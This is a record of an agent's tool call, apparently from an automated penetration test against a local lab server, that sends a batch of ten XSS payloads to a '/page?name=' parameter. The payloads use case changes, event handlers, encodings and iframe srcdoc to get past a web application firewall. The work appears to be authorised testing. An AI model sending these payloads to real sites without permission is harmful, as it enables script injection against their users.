# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to do_http_request if batch fails","directly_call_identifier":"waf_alert_setter_bypass_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32815","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"alert","max-body-size":8192,"method":"GET","paths":"/page?name=\u003cScRiPt\u003ealert(/XSS/)\u003c/ScRiPt\u003e\n/page?name=\u003cimg src=x onerror=alert(/XSS/)\u003e\n/page?name=\u003csvg onload=alert(/XSS/)\u003e\n/page?name=\u003cbody onload=alert(/XSS/)\u003e\n/page?name=\u003cdetails open ontoggle=alert(/XSS/)\u003e\n/page?name=\u003cmarquee onstart=alert(/XSS/)\u003e\n/page?name=\u003cinput onfocus=alert(/XSS/) autofocus\u003e\n/page?name=%3Cscript%3Ealert(%2FXSS%2F)%3C%2Fscript%3E\n/page?name=\u0026#60;script\u0026#62;alert(/XSS/)\u0026#60;/script\u0026#62;\n/page?name=\u003ciframe srcdoc=\"\u003cscript\u003ealert(/XSS/)\u003c/script\u003e\"\u003e","redirect-times":3,"timeout":10}}
```

